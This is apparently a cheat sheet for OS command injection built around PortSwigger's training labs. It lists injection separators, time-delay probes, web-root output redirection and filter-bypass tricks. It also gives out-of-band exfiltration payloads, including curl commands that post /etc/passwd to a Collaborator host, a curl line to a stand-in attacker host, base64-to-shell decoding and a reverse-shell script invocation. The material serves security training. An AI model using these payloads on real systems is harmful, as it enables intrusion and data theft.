# OS Command Injection — PortSwigger Labs Cheat Sheet (Remastered)

This document reorganizes PortSwigger Web Security Academy material and community lab notes by **exploitation path**, rather than by scattered payloads. Use it as an ordered checklist when testing command injection.

---

## 1. Core Separators and Command Substitution

Whether injection succeeds depends first on the **shell context** of the input: whether it is inside quotes, whether spaces or special characters are filtered, and whether the application appends extra arguments.

### General separators (Linux / Windows)

| Separator | Behavior | Notes |
|---|---|---|
| `&` | Runs the first command in the background and **executes the second command regardless of whether the first succeeds** | Often the most reliable general separator; it breaks out of appended arguments |
| `&&` | Executes the second command **only if the first succeeds** | Useful for confirming whether the injection point really executes commands |
| `\|` | Pipes stdout of the first command into stdin of the second | Commonly used for blind time-delay injection: `\| sleep 10` |

### Unix/Linux only

| Separator | Behavior |
|---|---|
| `;` | Executes commands sequentially regardless of the first command's result |
| Newline (`%0a` / `0x0a`) | Statement terminator; often missing from blacklists |
| `` `cmd` `` | Inline command substitution; result is embedded in the original command |
| `$(cmd)` | Same as backticks, easier to nest |

### Escaping quote context

If the input lands inside quotes in the original command, close the quote first and then inject:

```text
" ; whoami ; #
' ; whoami ; #
```

Use `#` to comment out the remaining original content.

---

## 2. Blind Injection Paths (in Priority Order)

When command output is not returned in the HTTP response, try the following paths in order. The three paths decrease in reliability but complement each other by scenario.

### Path 1: Time delay (most general)

Use this to **confirm whether injection exists**. It does not depend on output reflection or an external channel.

**Linux**

```bash
; sleep 10 ;
| sleep 10
& sleep 10 &
$(sleep 10)
`sleep 10`
```

**Windows**

```cmd
& ping -n 11 127.0.0.1 &
& timeout /t 10 &
```

`ping -n 11` sends 11 packets, which takes roughly 10 seconds. It can be less suspicious than `sleep` because `ping` is a common legitimate tool on servers.

> **Note:** If the application executes commands **asynchronously** (it returns immediately and the command runs in the background), time delays may be unreliable. In that case, go directly to Path 3.

### Path 2: Redirect output to the web root

If the server has a **writable web-accessible directory**, this is the fastest way to retrieve full output.

```bash
& whoami > /var/www/static/whoami.txt &
& whoami > /var/www/images/output.txt &
```

Then access `https://target-site/whoami.txt` in the browser.

In PortSwigger lab CINJ.03, the writable directory is `/var/www/images/`, and the payload is:

```text
' & whoami > /var/www/images/whoami.txt "
```

> Output redirection requires knowing the **physical path of the web root**. Common paths include `/var/www/html/`, `/var/www/static/`, and `/var/www/images/`. You can infer the path from error messages, `/etc/passwd` disclosure, path traversal probing, or other file disclosure issues.

### Path 3: Out-of-Band (OAST / Burp Collaborator)

When there is no output reflection and no writable web-accessible file, use a DNS or HTTP out-of-band channel. **PortSwigger official labs CINJ.04 and CINJ.05 both use this path.**

**First confirm out-of-band interaction**

```bash
& nslookup UNIQUE-ID.oastify.com &
& curl http://UNIQUE-ID.oastify.com/ &
```

**Exfiltrate data over DNS**

```bash
& nslookup `whoami`.UNIQUE-ID.oastify.com &
```

In Burp Collaborator, you will see a DNS query such as:

```text
wwwuser.UNIQUE-ID.oastify.com
```

The prefix is the result of `whoami`.

**Exfiltrate data over HTTP / curl**

```bash
& curl http://UNIQUE-ID.oastify.com/$(whoami) &
& curl -d "$(cat /etc/passwd)" http://UNIQUE-ID.oastify.com/ &
```

`curl -d` sends file contents as the POST body, which is useful for larger data.

---

## 3. Filter Bypass Quick Reference

When `;`, spaces, keywords, or slashes are filtered, try the following directions.

### Spaces are filtered

```bash
cat${IFS}/etc/passwd
cat$IFS$9/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
cat%09/etc/passwd
```

`${IFS}` is the shell's internal field separator, which contains space and tab by default. `$9` can sometimes replace a space depending on context. `{cat,/etc/passwd}` uses **brace expansion**, where the comma replaces the space.

### Keywords are filtered

```bash
w'h'o'am'i
wh""oami
who$@ami
a=who;b=ami;$a$b
```

### Slash `/` is filtered

```bash
${PATH:0:1}etc${PATH:0:1}passwd
cat${IFS}${PATH:0:1}etc${PATH:0:1}passwd
```

`${PATH:0:1}` is `/`.

### Command substitution / encoding bypass

```bash
echo d2hvYW1p | base64 -d | sh
$(printf '\x77\x68\x6f\x61\x6d\x69')
```

The second payload decodes to `whoami`.

### Comment truncation

If the injection point has shell-appended arguments after it, truncate them with `#`:

```bash
0xdf;bash${IFS}/tmp/rev.sh#
```

Everything after `#`, including the original appended `-p 22 hostname` and similar arguments, is ignored.

### Newline / tab fallback

Blacklists often target `;`, `&`, `|`, and spaces, but miss `%0a` and `%09`:

```text
productID=1%0awhoami
productID=1%0acurl%09http://ATTACKER/
```

---

## 4. PortSwigger Lab Payload Mapping

| Lab | Level | Path | Key payload |
|---|---|---|---|
| **CINJ.01** — OS command injection, simple case | Apprentice | Reflected output | `productId=1&storeId=1\|whoami` or `;whoami` |
| **CINJ.02** — Blind OS command injection with time delays | Practitioner | Time delay | `"; ping -c 10 127.0.0.1; echo "a` or `email=x\|\|ping+-c+10+127.0.0.1\|\|` |
| **CINJ.03** — Blind OS command injection with output redirection | Practitioner | Output redirection | `' & whoami > /var/www/images/whoami.txt "` |
| **CINJ.04** — Blind OS command injection with out-of-band interaction | Practitioner | OAST interaction | `` `nslookup UNIQUE-ID.oastify.com` `` |
| **CINJ.05** — Blind OS command injection with out-of-band data exfiltration | Practitioner | OAST exfiltration | `` $(nslookup `whoami`.UNIQUE-ID.oastify.com) `` |

> In CINJ.02, some notes use a Unicode dash in `ping –c 4 127.0.0.1`. When sending the actual request, use the ASCII hyphen: `ping -c 4 127.0.0.1`.

Additional Practitioner payload notes from the original notes:

```text
email=x||ping+-c+10+127.0.0.1||
email=x||whoami>var/www/images/output.txt||
ping -c 4 127.0.0.1; whoami
```

Command behavior examples:

```text
whoami ; pwd       -> executes two commands
whoami | pwd       -> executes both commands; the second receives piped stdin
whoami || pwd      -> executes pwd only if whoami fails
whoami && pwd      -> executes pwd only if whoami succeeds
sleep 5 &          -> background execution in many shells
echo $(whoami)     -> command substitution
echo `whoami`      -> command substitution
xxxx | sleep 5     -> blind OS command injection test
```

To escape letter filtering or confirm execution, use variants such as:

```text
;sleep 10;
& sleep 10 #
; sleep 10 ||
|| sleep 10 ||
; whoami > /var/www/images/output.txt
```

Check **every parameter**, not only the obvious ones.

---

## 5. Detection Checklist (Execute in Order)

During real testing, run the following sequence on **each parameter**. Do not skip steps.

1. **Reflection probe**  
   ```text
   ; echo UNIQUE ;
   & echo UNIQUE &
   | echo UNIQUE
   ```  
   If the `UNIQUE` string appears in the response, proceed to information gathering.

2. **Time delay**  
   ```text
   ; sleep 10 ;
   ```  
   Measure response time. If the delay is not obvious, try:
   ```text
   | sleep 10
   & sleep 10 &
   $(sleep 10)
   ```  
   On Windows:
   ```cmd
   & ping -n 11 127.0.0.1 &
   ```

3. **Output redirection**  
   If the web root path is known or can be inferred:
   ```bash
   & whoami > /var/www/static/o.txt &
   ```  
   Then fetch `/o.txt`.

4. **OAST interaction**  
   ```bash
   & nslookup UNIQUE.oastify.com &
   ```  
   Wait for a DNS query in Burp Collaborator.

5. **OAST exfiltration**  
   ```bash
   & nslookup `whoami`.UNIQUE.oastify.com &
   ```  
   Observe the subdomain prefix in Collaborator.

**Initial information-gathering commands once execution is confirmed**

| Purpose | Linux | Windows |
|---|---|---|
| Current user | `whoami` / `id` | `whoami` |
| Operating system | `uname -a` / `cat /etc/os-release` | `ver` |
| Network configuration | `ifconfig` / `ip a` | `ipconfig /all` |
| Processes | `ps -ef` | `tasklist` |

These are the initial reconnaissance commands recommended by PortSwigger.

---

## 6. Common Pitfalls

- **`||` is not an "OR pipe".**  
  `whoami || pwd` means "if `whoami` fails, execute `pwd`". It does not pipe the output of `whoami` into `pwd`. A pipe is the single vertical bar `|`.

- **`; whoami | pwd` executes two commands.**  
  `;` separates `whoami` and `pwd`. The `|` before `pwd` is just a pipe symbol; `whoami` output is piped to `pwd`, but `pwd` ignores stdin and still executes as the second command.

- **Asynchronous execution defeats time delays.**  
  If commands run asynchronously in the background, the `sleep` delay will not be reflected in the HTTP response time. PortSwigger explicitly states that CINJ.04 executes asynchronously, so time delay is not usable there; OAST is required.

- **Do not think in terms of "sanitizing" filters.**  
  PortSwigger explicitly notes that escaping shell metacharacters is fundamentally unreliable, and blacklist bypass space is large. In real testing, try different separators and encodings first rather than assuming a character is "safely filtered".
